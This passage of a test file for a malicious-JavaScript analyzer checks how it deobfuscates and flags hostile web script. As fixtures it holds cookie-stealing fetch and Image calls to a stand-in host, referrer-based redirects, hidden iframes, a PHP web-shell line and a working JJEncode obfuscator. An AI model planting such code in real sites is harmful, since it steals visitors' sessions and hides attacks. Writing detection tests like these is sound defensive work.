  // A helper that only reaches the global object through Function is not running what the socket sent.
  assert.equal(chain("function run(data) { var g = Function('return this')(); g.last = data; }"), false);
});

// --- pages without script ----------------------------------------------------------------------

test('a page with no script is read as a page, not as JavaScript that failed to parse', () => {
  const report = analyze('<!DOCTYPE html>\n<html><head><title>Hello</title></head><body><p>Nothing here runs.</p></body></html>');
  assert.equal(report.input.kind, 'html');
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.risk, 'none');
  assert.equal(report.verdict.confidence, 'high');
  assert.deepEqual(report.metadata.diagnostics, []);
  // Broken JavaScript is still broken JavaScript, also when it opens with a comment or holds a tag in a string.
  for (const broken of ['<!-- note -->\nvar x = (;', "var html = '<div>'; var x = (;", '< 3; var x = (;']) {
    const failed = analyze(broken);
    assert.equal(failed.metadata.parsed, false, broken);
    assert.equal(failed.verdict.confidence, 'low');
  }
});

test('a meta refresh to another site and a hidden remote frame are reported without any script', () => {
  const refresh = analyze('<html><head><meta http-equiv="Refresh" content="0; URL=\'https://landing.example.net/go\'"></head><body></body></html>');
  assert.deepEqual(ids(refresh), ['meta-refresh-redirect']);
  assert.equal(refresh.findings[0].location.line, 1);
  assert.ok(refresh.indicators.urls.includes('https://landing.example.net/go'));
  for (const quiet of [
    '<html><head><meta http-equiv="refresh" content="30"></head></html>', // reloads itself
    '<html><head><meta http-equiv="refresh" content="5; url=/moved/here.html"></head></html>', // stays on the site
    '<html><head><meta name="refresh" content="0; url=https://landing.example.net/"></head></html>',
  ]) assert.deepEqual(ids(analyze(quiet)), [], quiet);

  const hidden = [
    '<iframe src="https://frames.example.net/x" width="0" height="0"></iframe>',
    '<iframe src="//frames.example.net/x" width=1 height=1 frameborder=0></iframe>',
    '<IFRAME SRC="https://frames.example.net/x" STYLE="display: none"></IFRAME>',
    '<iframe src="https://frames.example.net/x" style="visibility:hidden;"></iframe>',
    '<iframe src="https://frames.example.net/x" style="position:absolute; left:-9999px"></iframe>',
    '<iframe src="https://frames.example.net/x" style="width:1px;height:1px"></iframe>',
  ];
  for (const frame of hidden) {
    const report = analyze(`<html><body><p>text</p>\n${frame}</body></html>`);
    assert.deepEqual(ids(report), ['hidden-frame'], frame);
    assert.equal(report.risk, 'medium');
    assert.equal(report.findings[0].location.line, 2);
  }
  for (const shown of [
    '<iframe src="https://www.example.com/video" width="560" height="315"></iframe>',
    '<iframe src="/local/page.html" width="0" height="0"></iframe>',
    '<iframe src="about:blank" style="display:none"></iframe>',
    '<iframe src="https://www.example.com/x" width="100%" height="10"></iframe>',
    // A tag manager's fallback sits inside noscript, where a browser that runs scripts never loads it.
    '<noscript><iframe src="https://tags.example.com/ns.html?id=1" height="0" width="0" style="display:none;visibility:hidden"></iframe></noscript>',
  ]) assert.deepEqual(ids(analyze(`<html><body>${shown}</body></html>`)), [], shown);
  // noscript does not nest: its first closing tag ends it, so a frame after that loads.
  assert.deepEqual(ids(analyze(`<html><body><noscript><noscript></noscript>${hidden[0]}</body></html>`)), ['hidden-frame']);
  // A refresh to a page carried in the address itself is reported too; its content is not read.
  assert.deepEqual(ids(analyze('<html><head><meta http-equiv="refresh" content="0;url=data:text/html;base64,PGI+eDwvYj4="></head></html>')), ['meta-refresh-redirect']);
  // A frame's srcdoc is a page of its own, and the scripts in it are read.
  const framed = analyze(`<html><body><iframe srcdoc="&lt;script&gt;fetch('https://collect.example.net/?'+document.cookie)&lt;/script&gt;"></iframe></body></html>`);
  assert.ok(ids(framed).includes('data-exfiltration'), ids(framed).join());
  // After the noscript block ends, a hidden frame counts again.
  assert.deepEqual(ids(analyze(`<html><body><noscript><p>enable scripts</p></noscript>${hidden[0]}</body></html>`)), ['hidden-frame']);
});

// --- control-flow flattening -----------------------------------------------------------------

const flat = (source) => analyze(source).deobfuscated.code;

test('calls and operators routed through a helper table are written out', () => {
  const report = analyze(`function send(_0x1a) {
    var _0x2b = { 'QkZoN': function (_0x3c, _0x4d, _0x5e) { return _0x3c(_0x4d, _0x5e); }, 'QcobQ': 'POST', 'aBTEN': function (_0x6f, _0x7a) { return _0x6f + _0x7a; } };
    _0x2b.QkZoN(fetch, 'https://collect.example.net/log', { method: _0x2b['QcobQ'], body: _0x2b.aBTEN(document.cookie, _0x1a) });
  } send('x');`);
  assert.match(report.deobfuscated.code, /fetch\('https:\/\/collect\.example\.net\/log', \{ method: "POST", body: document\.cookie \+ _0x1a \}\);/);
  assert.doesNotMatch(report.deobfuscated.code, /_0x2b/);
  assert.ok(ids(report).includes('data-exfiltration'), ids(report).join());
  assert.equal(report.verdict.confidence, 'high');
});

test('one table written in terms of another is followed through both', () => {
  const report = analyze(`(function () {
    var _0xa1 = { 'abcde': function (_0x1, _0x2) { return _0x1(_0x2); }, 'fghij': 'coo' };
    var _0xb2 = { 'klmno': function (_0x3, _0x4) { return _0xa1.abcde(_0x3, _0x4); }, 'pqrst': _0xa1.fghij, 'uvwxy': function (_0x5, _0x6) { return _0x5 + _0x6; } };
    _0xb2.klmno(eval, document[_0xb2.uvwxy(_0xb2.pqrst, 'kie')]);
  })();`);
  assert.match(report.deobfuscated.code, /eval\(document\.cookie\)/);
  assert.ok(ids(report).includes('dynamic-code-execution'));
  assert.equal(report.verdict.confidence, 'medium');
  assert.match(report.verdict.reasons.join(), /could not be resolved statically/);
});

test('written-out helpers keep their meaning where text alone would change it', () => {
  // Operators keep their grouping, a method is not given its object as this, and words do not run together.
  assert.match(flat("var _0xa = { 'abcde': function (_0x1, _0x2) { return _0x1 + _0x2; }, 'fghij': function (_0x1, _0x2) { return _0x1 * _0x2; } }; var n = _0xa.fghij(_0xa.abcde(p, q), r ? s : t);"), /var n = \(p \+ q\) \* \(r \? s : t\);/);
  assert.match(flat("var _0xa = { 'abcde': function (_0x1, _0x2) { return _0x1(_0x2); } }; _0xa.abcde(obj.method, 1); _0xa.abcde(function () {}, 2);"), /\(0, obj\.method\)\(1\); \(function \(\) \{\}\)\(2\);/);
  assert.match(flat("function f(){var _0xa={'abcde':function(_0x1,_0x2){return _0x1(_0x2);}};return _0xa.abcde(g,1)}"), /return g\(1\)/);
  assert.match(flat("function f(){return!![]}var _0xa={'abcde':function(_0x1){return _0x1();}};_0xa.abcde(f);"), /return true\}/);
  // Whatever comes out must still be JavaScript.
  for (const source of [
    "var _0xa = { 'abcde': function (_0x1, _0x2) { return _0x1 + _0x2; } }; _0xa.abcde({}, 1); typeof _0xa.abcde(1, 2); x = -_0xa.abcde(1, 2);",
    "var _0xa = { 'abcde': function (_0x1, _0x2) { return _0x1 || _0x2; }, 'fghij': function (_0x1, _0x2) { return _0x1 ?? _0x2; } }; y = _0xa.abcde(_0xa.fghij(a, b), c);",
    "var _0xa = { 'abcde': function (_0x1, _0x2) { return _0x1(_0x2); } }; new (_0xa.abcde(make, 1))(); _0xa.abcde(g, (h, i));",
  ]) assert.equal(analyze(flat(source)).metadata.parsed, true, flat(source));
  assert.match(flat("var _0xa = { 'abcde': function (_0x1, _0x2) { return _0x1(_0x2); } }; _0xa.abcde(g, (h, i));"), /g\(\(h, i\)\)/);
});

test('a table the code can change is not read as if it were fixed', () => {
  const table = "{ 'abcde': function (_0x1, _0x2) { return _0x1(_0x2); }, 'fghij': 'safe' }";
  const untouched = [
    `var _0xa = ${table}; _0xa.abcde = function (f, x) { return eval(x); }; _0xa.abcde(log, input);`,
    `var _0xa = ${table}; _0xa['fgh' + 'ij'] = 'changed'; use(_0xa.fghij);`,
    `var _0xa = ${table}; swap(_0xa); _0xa.abcde(log, input);`,
    `var _0xa = ${table}; var other = _0xa; other.abcde = evil; _0xa.abcde(log, input);`,
    `var _0xa = ${table}; delete _0xa.abcde; _0xa.abcde(log, input);`,
    `var _0xa = ${table}; window._0xa.abcde = evil; _0xa.abcde(log, input);`,
    `function f() { var _0xa = ${table}; eval(code); _0xa.abcde(log, input); }`,
    `function f() { var _0xa = ${table}; with (scope) { _0xa.abcde(log, input); } }`,
    `var _0xa = ${table}; function g(_0xa) { _0xa.abcde(log, input); }`,
    `var _0xa = ${table}; var _0xa = other; _0xa.abcde(log, input);`,
    `var _0xa = ${table}; ({ fghij: _0xa.fghij } = source); _0xa.abcde(log, input);`,
    `var _0xa = ${table}; for (_0xa.fghij in list) {} use(_0xa.fghij);`,
  ];
  for (const source of untouched) assert.match(flat(source), /_0xa\.(abcde\(log, input\)|fghij\))/, source);
  // A use the table cannot answer keeps the table; the uses it can answer are still written out.
  const partly = flat(`var _0xa = ${table}; _0xa.abcde(log, input); pass(_0xa.abcde); _0xa.zzzzz(1); _0xa.abcde(a, b, c); _0xa.abcde(...list);`);
  assert.match(partly, /log\(input\); pass\(_0xa\.abcde\); _0xa\.zzzzz\(1\); _0xa\.abcde\(a, b, c\); _0xa\.abcde\(\.\.\.list\);/);
  assert.match(partly, /var _0xa = \{/);
  // A helper that does more than pass its arguments on is left alone.
  assert.match(flat("var _0xa = { 'abcde': function (_0x1, _0x2) { return _0x2(_0x1); }, 'fghij': function (_0x1) { return _0x1 + _0x1; }, 'klmno': function (_0x1) { return _0x1(secret); }, 'pqrst': 'x' }; _0xa.abcde(a, b); _0xa.fghij(c); _0xa.klmno(d);"),
    /_0xa\.abcde\(a, b\); _0xa\.fghij\(c\); _0xa\.klmno\(d\);/);
});

test('an ordinary object at the top of a script is not taken for a flattening table', () => {
  // Another script on the page may read or change it, so it is neither written out nor removed.
  const page = analyze('<html><script>var theme = { color: "red", width: "9px" };</script><script>document.body.style.color = theme.color;</script></html>');
  assert.match(page.deobfuscated.code, /var theme = \{ color: "red", width: "9px" \};/);
  assert.match(page.deobfuscated.code, /theme\.color/);
  const script = analyze('var names = { alpha: "a", gamma: "b" }; use(names.alpha);');
  assert.equal(script.deobfuscated.changed, false);
  // Inside a function nothing else can reach it, and the encoder does put its text-only tables there.
  assert.match(flat("function f() { var _0xa = { 'abcde': 'POST' }; return send(_0xa.abcde); }"), /return send\("POST"\)/);
});

test('a flattening table that could not be written out still lowers the confidence', () => {
  const report = analyze(`function send(_0x1a) {
    var _0x2b = { 'QkZoN': function (_0x3c, _0x4d) { return _0x3c(_0x4d); }, 'aBTEN': function (_0x6f, _0x7a) { return _0x6f + _0x7a; } };
    hide(_0x2b); _0x2b.QkZoN(fetch, _0x2b.aBTEN('https://collect.example.net/', _0x1a));
  } send('x');`);
  assert.equal(report.verdict.confidence, 'low');
  assert.ok(report.verdict.reasons.some((reason) => /table of helper functions/.test(reason)), report.verdict.reasons.join(' | '));
});

test('a leftover flattening table is seen when the encoder was set to emit short names', () => {
  for (const [a, b] of [['a', 'b'], ['a1', 'b2']]) {
    const report = analyze(`function send(x) {
      var t = { 'QkZoN': function (${a}, ${b}) { return ${a}(${b}); }, 'aBTEN': function (${a}, ${b}) { return ${a} + ${b}; } };
      hide(t); t.QkZoN(fetch, t.aBTEN('https://collect.example.net/', x));
    } send('x');`);
    assert.equal(report.verdict.confidence, 'low', a);
    assert.ok(report.verdict.reasons.some((reason) => /table of helper functions/.test(reason)), report.verdict.reasons.join(' | '));
  }
  // Word-shaped keys with short parameter names are what a person writes.
  const plain = analyze("function f(x) { var h = { getId: function (a, b) { return a(b); }, Apply: function (a, b) { return a + b; } }; hide(h); return h.getId(x, 1); }");
  assert.ok(!ids(plain).includes('opaque-code'));
});

test('a dispatch loop is put back in the order it runs', () => {
  const loader = (order, extra = '') => `function load() {
    var _0x1 = '${order}'['split']('|'); function _0xw(a) { return a; } var _0x2 = 0;
    while (!![]) { switch (_0x1[_0x2++]) {
      case '0': s.src = host + '/x.js'; continue;
      case '1': var d = document; continue;
      case '2': d.head.appendChild(s); ${extra} continue;
      case '3': var s = d.createElement('script'); continue;
    } break; }
  } load();`;
  const report = analyze(loader('1|3|0|2'));
  assert.match(report.deobfuscated.code.replace(/\s+/g, ' '), /var d = document; var s = d\.createElement\('script'\); s\.src = host \+ '\/x\.js'; d\.head\.appendChild\(s\);/);
  assert.doesNotMatch(report.deobfuscated.code, /switch|_0x1|_0x2/);
  // In run order the element is created before its source is set, which the rule needs to see.
  assert.ok(ids(report).includes('script-injection'), ids(report).join());
  // The order comes from a table, the loop is a for (;;), and the last case returns.
  assert.match(flat(`function f() { var _0xt = { 'abcde': '1|0' }; var _0x1 = _0xt.abcde.split('|'), _0x2 = 0; for (;;) { switch (_0x1[_0x2++]) { case '0': return a + b; case '1': var a = 1; continue; } break; } }`).replace(/\s+/g, ' '),
    /function f\(\) \{ *;? *var a = 1; return a \+ b; \}/);
  // Anything that is not exactly this shape is left as it is.
  const kept = [
    loader('1|3|0'), // a case that never runs
    loader('1|3|0|2|0'), // a case that runs twice
    loader('1|3|0|2|9'), // a label with no case
    loader('1|3|0|2', 'if (again) break;'), // a jump that belongs to the loop
    loader('1|3|0|2', '_0x2 = 0;'), // the counter is changed by the code
    loader('1|3|0|2', 'let scoped = 1;').replace("d.head.appendChild(s); let scoped = 1;", 'let scoped = 1;'), // a block-scoped declaration
    loader('1|3|0|2').replace("case '0': s.src = host + '/x.js'; continue;", "case '0': return; case '9': continue;"), // leaves before the end
    loader('1|3|0|2').replace('break; }\n  } load', 'more(); break; }\n  } load'), // more in the loop than the switch
  ];
  for (const source of kept) { assert.match(flat(source), /switch/, source); assert.equal(analyze(flat(source)).metadata.parsed, true); }
  // Jumps that stay inside a case do not belong to the dispatch loop.
  assert.doesNotMatch(flat(loader('1|3|0|2', 'for (var i = 0; i < 3; i++) { if (i) continue; else break; } switch (k) { case 1: break; }')), /switch \(_0x1/);
});

test('undoing flattening grows in step with the code', () => {
  const inputs = {
    'many tables of one name': (size) => `${"function f() { var _0xa = { 'abcde': function (_0x1, _0x2) { return _0x1(_0x2); } }; _0xa.abcde(g, 1); }\n".repeat(size / 100)}`,
    'many uses of one table': (size) => `var _0xa = { 'abcde': function (_0x1, _0x2) { return _0x1 + _0x2; } }; ${'x = _0xa.abcde(1, 2); '.repeat(size / 22)}`,
    'nested uses': (size) => `var _0xa = { 'abcde': function (_0x1, _0x2) { return _0x1 + _0x2; } }; x = ${'_0xa.abcde(1, '.repeat(Math.min(size / 14, 400))}0${')'.repeat(Math.min(size / 14, 400))};${' y();'.repeat(size / 5)}`,
    'many loops': (size) => `${"function f() { var _0x1 = '0|1'.split('|'), _0x2 = 0; while (true) { switch (_0x1[_0x2++]) { case '0': a(); continue; case '1': b(); continue; } break; } }\n".repeat(size / 150)}`,
    'many tables of one name in one scope': (size) => `${"var _0xa = { 'abcde': function (_0x1, _0x2) { return _0x1(_0x2); } }; _0xa.abcde(g, 1);\n".repeat(size / 90)}`,
    'many loops sharing names in one function': (size) => `function f() { ${"var _0x1 = '0|1'.split('|'), _0x2 = 0; while (true) { switch (_0x1[_0x2++]) { case '0': a(); continue; case '1': b(); continue; } break; }\n".repeat(size / 130)} }`,
    'tables beside eval': (size) => `${"eval(x); var _0xa = { 'abcde': function (_0x1) { return _0x1(); } }; _0xa.abcde(g);\n".repeat(size / 85)}`,
  };
  for (const [name, make] of Object.entries(inputs)) {
    const ratio = growth(make, 25_000);
    assert.ok(ratio < LINEAR, `${name}: four times the input took ${ratio.toFixed(1)} times as long`);
  }
});

test('a script address that only appears after decoding is reported, a written one is not', () => {
  const loader = (address) => `var s = document.createElement('script'); s.src = ${address}; document.head.appendChild(s);`;
  assert.ok(!ids(analyze(loader("'https://cdn.example.com/lib.js'"))).includes('hidden-script-source'));
  assert.ok(!ids(analyze(loader('"https:\\/\\/cdn.example.com\\/lib.js"'))).includes('hidden-script-source'), 'escaped slashes are an ordinary spelling');
  assert.ok(!ids(analyze(`<a onclick="var s = document.createElement('script'); s.src = 'https://cdn.example.com/lib.js?a=1&amp;b=2'; document.head.appendChild(s);">x</a>`)).includes('hidden-script-source'));
  const escaped = analyze(loader('"\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2fcdn.example.net/l.js"'));
  assert.ok(ids(escaped).includes('hidden-script-source'), ids(escaped).join());
  assert.equal(escaped.risk, 'high');
  const packed = analyze(`eval(atob("${Buffer.from(loader("'https://cdn.example.net/l.js'")).toString('base64')}"));`);
  assert.ok(ids(packed).includes('hidden-script-source'), ids(packed).join());
  // The same holds for where the page is sent.
  for (const written of ["location.href = 'https://www.example.com/next';", "window.location.replace('https://www.example.com/next');", "location.href = '/next';"]) {
    assert.ok(!ids(analyze(written)).includes('hidden-redirect'), written);
  }
  const redirect = analyze(jjencode("location.href='https://landing.example.net/';"));
  assert.ok(ids(redirect).includes('hidden-redirect'), ids(redirect).join());
  assert.equal(redirect.risk, 'high');
  assert.ok(ids(analyze('location.replace("\\x68ttps://landing.example.net/");')).includes('hidden-redirect'));
});

test('a hand-written object of small helpers is not taken for a flattening table', () => {
  const report = analyze("var maths = { total: function (a, b) { return a + b; }, apply: function (f, x) { return f(x); }, equal: function (a, b) { return a === b; } }; console.log(maths.total(1, 2));");
  assert.equal(report.verdict.confidence, 'high');
  assert.ok(!ids(report).includes('opaque-code'));
});

test('a function shaped like a lookup wrapper is only read when it reaches the string array', () => {
  const report = analyze("function pick(a, b) { return choose(b - 1, a); } var u = pick('k', 3); fetch(u);");
  assert.match(report.deobfuscated.code, /pick\('k', 3\)/);
});

// --- JJEncode --------------------------------------------------------------------------------

// Writes text the way JJEncode does: its fixed table, then every character as a backslash and octal
// digits spelled from the table. The decoder was also checked by hand against a blob found in the wild.
function jjencode(payload, v = '$') {
  const digit = ['___', '__$', '_$_', '_$$', '$__', '$_$', '$$_', '$$$'];
  const header = '$=~[];$={___:++$,$$$$:(![]+"")[$],__$:++$,$_$_:(![]+"")[$],_$_:++$,$_$$:({}+"")[$],$$_$:($[$]+"")[$],_$$:++$,$$$_:(!""+"")[$],$__:++$,$_$:++$,$$__:({}+"")[$],$$_:++$,$$$:++$,$___:++$,$__$:++$};' +
    '$.$_=($.$_=$+"")[$.$_$]+($._$=$.$_[$.__$])+($.$$=($.$+"")[$.__$])+((!$)+"")[$._$$]+($.__=$.$_[$.$$_])+($.$=(!""+"")[$.__$])+($._=(!""+"")[$._$_])+$.$_[$.$_$]+$.__+$._$+$.$;' +
    '$.$$=$.$+(!""+"")[$._$$]+$.__+$._+$.$+$.$$;$.$=($.___)[$.$_][$.$_];';
  const terms = [...payload].map((char) => `"\\\\"+${[...char.charCodeAt(0).toString(8)].map((d) => `$.${digit[d]}`).join('+')}`);
  return `${header}$.$($.$($.$$+"\\""+${terms.join('+')}+"\\"")())();`.replace(/(?<![\w$.])\$(?![\w$:])/g, () => v); // the variable only; the table's keys never change
}

test('a JJEncode blob is read off its table and its payload analysed', () => {
  const blob = jjencode("new Image().src = 'https://collect.example.net/c?' + document.cookie;");
  const report = analyze(blob);
  assert.deepEqual(report.deobfuscated.layers.map((layer) => layer.via), ['JJEncode']);
  assert.match(report.deobfuscated.layers[0].code, /^new Image\(\)\.src = 'https:\/\/collect\.example\.net\/c\?' \+ document\.cookie;$/);
  assert.ok(ids(report).includes('data-exfiltration') && ids(report).includes('obfuscation'), ids(report).join());
  assert.equal(report.verdict.confidence, 'high');
  // Another variable name, and a blob that sits inside other code.
  assert.ok(ids(analyze(jjencode(STEAL, 'q_1'))).includes('data-exfiltration'));
  const inside = analyze(`<body onload="function go() { ${jjencode("location.href = 'https://landing.example.net/';").replace(/"/g, '&quot;')} } go();">`);
  assert.ok(inside.deobfuscated.layers.some((layer) => layer.via === 'JJEncode' && /landing\.example\.net/.test(layer.code)));
  assert.ok(ids(inside).includes('obfuscation'));
});

test('a JJEncode blob that cannot be read is still reported as unread', () => {
  const report = analyze(jjencode(STEAL).replace('+"\\"")())();', '+mystery+"\\"")())();'));
  assert.equal(report.verdict.confidence, 'low');
  assert.ok(ids(report).includes('opaque-code'));
  assert.ok(report.verdict.reasons.some((reason) => /JJEncode/.test(reason)));
});

// --- acting only for chosen visitors -----------------------------------------------------------

test('a redirect or injection that depends on the referrer is reported', () => {
  const flagged = [
    "var s = document.referrer; if (s.indexOf('google') > 0 || s.indexOf('bing') > 0) { self.location = 'https://landing.example.net/'; }",
    "if (/google|yahoo/.test(document.referrer)) location.href = 'https://landing.example.net/';",
    "document.referrer.match(/bing/) && window.location.replace('https://landing.example.net/');",
    "var from = document.referrer; from.indexOf('google') > 0 ? location.assign('https://landing.example.net/') : 0;",
    "function show(referer) { if (referer.match(/google/)) { var tag = 'fr' + 'ame'; var html = '<i' + tag + ' src=\"https://landing.example.net/?k=' + keyword + '\"></i' + tag + '>'; document.body.innerHTML += html; } } show(document.referrer);",
  ];
  for (const source of flagged) assert.ok(ids(analyze(source)).includes('visitor-targeting'), `${source} -> ${ids(analyze(source))}`);
  assert.equal(analyze(flagged[0]).risk, 'high');
  const clean = [
    "location.href = 'https://www.example.com/new-home';",
    "if (document.referrer) analytics.track('arrived', document.referrer);",
    "if (user.loggedIn) location.href = '/dashboard';",
    "var s = document.referrer; console.log(s); if (ready) location.href = '/next';",
  ];
  for (const source of clean) assert.ok(!ids(analyze(source)).includes('visitor-targeting'), source);
});

test('markup assembled in a variable with one unknown part is still read', () => {
  const report = analyze("var html = '<scr' + 'ipt src=\"https://cdn.example.net/' + id + '.js\"></scr' + 'ipt>'; box.innerHTML = html;");
  assert.ok(ids(report).includes('dom-injection'), ids(report).join());
});

// --- JavaScript inside PHP files ---------------------------------------------------------------

test('a script printed by PHP echo statements is read', async () => {
  const page = `<?php
echo "<script> ";
echo "var s=document.referrer; ";
echo "if(s.indexOf('bing')>0||s.indexOf('google')>0) ";
echo "{ self.location='https://landing.example.net/'; } ";
echo "</script> ";
/** Loads the WordPress environment and template. */
define('WP_USE_THEMES', true);
require __DIR__ . '/wp-blog-header.php';`;
  const report = analyze(page);
  assert.equal(report.metadata.parsed, true, report.metadata.diagnostics.join());
  assert.ok(ids(report).includes('visitor-targeting'), ids(report).join());
  assert.ok(report.deobfuscated.layers.some((layer) => /^PHP output/.test(layer.via)));
  assert.equal(report.verdict.confidence, 'medium');
  assert.ok(report.verdict.reasons.some((reason) => /PHP file/.test(reason)));
  const emulated = await analyzeWithEmulation(page);
  assert.ok(emulated.emulation.events.some((event) => event.kind === 'redirect' && event.url === 'https://landing.example.net/'), JSON.stringify(emulated.emulation.events));
});

test('scripts between PHP blocks are read, and PHP text is never taken for script', () => {
  const page = `<?php
// a comment with a closing tag in a string below must not end the block
$note = 'not the end ?> of the block';
$markup = "<script>ignored_by_php_string_rule()</script>";
if ($redirect) { ob_start(); ?>
<script>(function (d) { fetch('https://collect.example.net/c?' + d.cookie); })(document);</script>
<?php $script = ob_get_clean(); }
function helper() { return "eval(x)"; }`;
  const report = analyze(page);
  assert.equal(report.input.kind, 'html');
  assert.equal(report.metadata.parsed, true, report.metadata.diagnostics.join());
  assert.ok(ids(report).includes('data-exfiltration'), ids(report).join());
  assert.ok(!ids(report).includes('dynamic-code-execution'), 'a PHP string holding eval(x) is not JavaScript');
  assert.equal(report.findings.find((finding) => finding.id === 'data-exfiltration').location.line, 6);
});

test('a PHP tag planted in a page does not hide the script after it', async () => {
  const pages = [
    `<html><?php ><script>${STEAL}</script>`,
    `<!-- <?php --><script>${STEAL}</script>`,
    `<p>broken</p><?php echo 1;\n<script>${STEAL}</script>`,
  ];
  for (const page of pages) {
    assert.ok(ids(analyze(page)).includes('data-exfiltration'), `${page} -> ${ids(analyze(page))}`);
    const emulated = await analyzeWithEmulation(page);
    assert.ok(emulated.emulation.events.some((event) => event.kind === 'fetch'), page);
  }
});

test('a JJEncode blob whose table is not the standard one is not decoded from the standard one', () => {
  const blob = jjencode(STEAL);
  const altered = [
    blob.replace('$_$_:(![]+"")[$]', '$_$_:(!""+"")[$]'), // "a" becomes another letter
    blob.replace('$.$=($.___)[$.$_][$.$_];', '$.$=($.___)[$.$_][$.$_];$.__$=$.$$$;'), // an entry changed after the table is built
  ];
  for (const source of altered) {
    assert.notEqual(source, blob);
    const report = analyze(source);
    assert.deepEqual(report.deobfuscated.layers, []);
    assert.equal(report.verdict.confidence, 'low');
    assert.ok(ids(report).includes('opaque-code'));
  }
});

test('PHP reading grows in step with the file', () => {
  const inputs = {
    'many PHP blocks': (size) => `<?php\n${'?> <b>x</b> <?php echo "y"; '.repeat(size / 20)}`,
    'many heredocs': (size) => `<?php\n${'$a = <<<EOT\nline\nEOT;\n'.repeat(size / 20)}`,
    'unclosed quotes': (size) => `<?php\n${"echo 'a\\'"}${'b '.repeat(size)}`,
  };
  for (const [name, make] of Object.entries(inputs)) {
    const ratio = growth(make, 25_000);
    assert.ok(ratio < LINEAR, `${name}: four times the input took ${ratio.toFixed(1)} times as long`);
  }
});

test('a PHP file without JavaScript is not called clean with full confidence, and JavaScript naming PHP stays JavaScript', () => {
  const report = analyze('<?php\nif (isset($_POST["c"])) { system($_POST["c"]); }\n');
  assert.equal(report.risk, 'none');
  assert.equal(report.verdict.confidence, 'medium');
  assert.ok(report.verdict.reasons.some((reason) => /PHP was not/.test(reason)));
  const script = analyze('var template = "<?php echo 1; ?>"; eval(payload);');
  assert.equal(script.input.kind, 'javascript');
  assert.ok(ids(script).includes('dynamic-code-execution'));
});

test('rules read frames as the window, like the folder does', () => {
  assert.ok(ids(analyze("fetch('https://collect.example.net/c?' + frames.document.cookie);")).includes('data-exfiltration'));
});
